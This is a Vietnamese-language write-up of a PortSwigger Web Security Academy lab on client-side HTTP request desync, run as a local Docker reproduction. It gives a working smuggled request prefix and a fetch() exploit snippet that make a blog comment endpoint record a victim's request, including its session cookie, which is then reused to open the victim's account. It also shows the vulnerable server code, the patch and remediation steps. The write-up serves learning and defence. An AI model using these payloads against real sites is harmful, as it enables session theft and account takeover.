# Client-side desync (Bản tiếng Việt)

Tái hiện white-box lab **"Client-side desync"** (EXPERT) của PortSwigger Web
Security Academy — một kiểu tấn công HTTP request smuggling do *trình duyệt
của nạn nhân* gây ra (client-side), vì server bỏ qua header `Content-Length`
trên endpoint redirect.

Nguồn: PortSwigger Web Security Academy —
[Client-side desync](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync)

## 1. TL;DR — chạy nhanh

```bash
cd Advanced-topics/http-request-smuggling/client-side-desync
docker compose up --build
# server lỗi ở :6500, server đã vá ở :6501

# chạy nguyên chuỗi tấn công (Python thuần, không cần cài gì):
py tests/verify_client_side_desync.py     # -> RESULT: SOLVED (10 passed, 0 failed)
```

## 2. Thử thách

Trang lab là một blog. Server redirect `GET /` -> `/en`. Một số endpoint bỏ
qua header `Content-Length` của request đến — nếu gửi `POST /` với
`Content-Length: 50` nhưng body rỗng, server trả về ngay lập tức thay vì
chờ đủ 50 bytes. Mọi byte bạn gửi sau phần header sẽ được parse như
**request tiếp theo** trên cùng kết nối keep-alive — đó là **client-side
desync** (desync phía client).

Mục tiêu: khiến trình duyệt nạn nhân phát ra một request mà phần đầu của
nó bị một "gadget" bình luận blog ghi lại, làm rò rỉ cookie `session` của
nạn nhân, rồi dùng cookie đánh cắp để mở `/en/my-account`.

## 3. Giải từng bước (bám sát solution chính thức)

1. **Tìm vector desync.** `POST /` với `Content-Length: 1+` và body rỗng trả
   về `302` ngay lập tức — server chưa hề đọc body.
2. **Smuggle một prefix.** Trên một kết nối keep-alive, gửi:

   ```
   POST / HTTP/1.1
   Host: localhost
   Content-Length: <độ dài prefix>
   Connection: keep-alive

   POST /en/post/comment HTTP/1.1
   Host: localhost
   Cookie: session=<attacker>
   Content-Length: 300            <-- đủ lớn để "nuốt" request tiếp theo
   Content-Type: application/x-www-form-urlencoded
   Connection: keep-alive

   csrf=...&postId=1&name=...&comment=
   ```

   Server trả `302` cho `POST /` bên ngoài rồi parse prefix như request tiếp
   theo: một comment POST khai báo body 300 bytes.
3. **Request tiếp theo của nạn nhân.** Trình duyệt nạn nhân rồi đó gửi
   `GET /en` trên cùng kết nối. Các byte này rơi **vào trong** body 300
   bytes của comment — nên comment được lưu sẽ chứa request line + header
   `Cookie:` của nạn nhân.
4. **Trong trình duyệt thật**, chuỗi này được điều khiển bằng `fetch()` từ
   một trang exploit:

   ```js
   fetch('/', {method:'POST', body:'POST /en/post/comment HTTP/1.1\r\n...\r\n\r\ncsrf=...&comment=', mode:'cors', credentials:'include'})
     .catch(() => fetch('/capture-me', {mode:'no-cors', credentials:'include'}));
   ```

   `mode:'cors'` cố tình gây lỗi CORS để trình duyệt *không* follow redirect,
   và `catch()` phát request tiếp theo trên cùng kết nối. (Bản test của
   mình mô phỏng bằng HTTP thuần.)
5. **Đọc dữ liệu rò rỉ.** Attacker mở `/en/post?postId=1` — comment hiển thị
   `GET /en HTTP/1.1 ... Cookie: session=<victim>`.
6. **Dùng cookie.** `GET /en/my-account` với session cookie của nạn nhân
   -> trang account -> **solved**.

## 4. White-box: code lỗ hổng

`server.py` — handler lỗi cho `POST /`:

```python
def do_POST(self):
    ...
    if path == '/':
        # LỖI: trả về mà KHÔNG đọc body đã khai báo.
        # self._read_body_cl() không bao giờ được gọi ở đây.
        self._send(302, '', extra=[('Location', '/en')])
        return
```

Vì body không bị đọc, dữ liệu client gửi sau header vẫn còn trong buffer
socket và bị parse thành request tiếp theo — đó là desync. Gadget comment
(`/en/post/comment`) lưu raw bytes khi không có field `comment`, biến desync
thành rò rỉ cookie.

`secure-server.py` — bản vá: `do_POST` trên `/` gọi `self._read_body_cl()`
trước khi trả về, nên body luôn được đọc hết và kết nối đồng bộ. Comment
cũng được HTML-escape.

## 5. Cách khắc phục

* **Luôn đọc (hoặc từ chối rõ ràng) request body** trước khi trả về, bất kể
  endpoint nào. Đừng bao giờ cho rằng endpoint "không có body".
* Từ chối request khi `Content-Length` không khớp với những gì parser thực sự
  cần, hoặc đóng kết nối thay vì keep-alive khi nghi ngờ.
* HTML-escape mọi dữ liệu phản chiếu từ input người dùng (ở đây là comment).
* Nói chung: coi `Content-Length` là dữ liệu không đáng tin. Nếu server
  không cần body cho một endpoint, trả `411 Length Required` hoặc đọc rồi bỏ.

## 6. Checklist học tập

- [ ] Client-side desync = kết nối của *trình duyệt* bị desync, không phải proxy.
- [ ] `fetch()` với `mode:'cors'` + `credentials:'include'` dùng lại kết nối
       keep-alive của trình duyệt — đó là phương tiện vận chuyển.
- [ ] Gây lỗi CORS cố tình + `.catch()` giữ toàn bộ chuỗi trên một kết nối.
- [ ] Một endpoint "gadget" phản chiếu/lưu raw request bytes biến desync
       thành đánh cắp dữ liệu.
- [ ] Server phải đọc body theo `Content-Length` ở *mọi* endpoint.

---
*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Client-side desync](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync).*
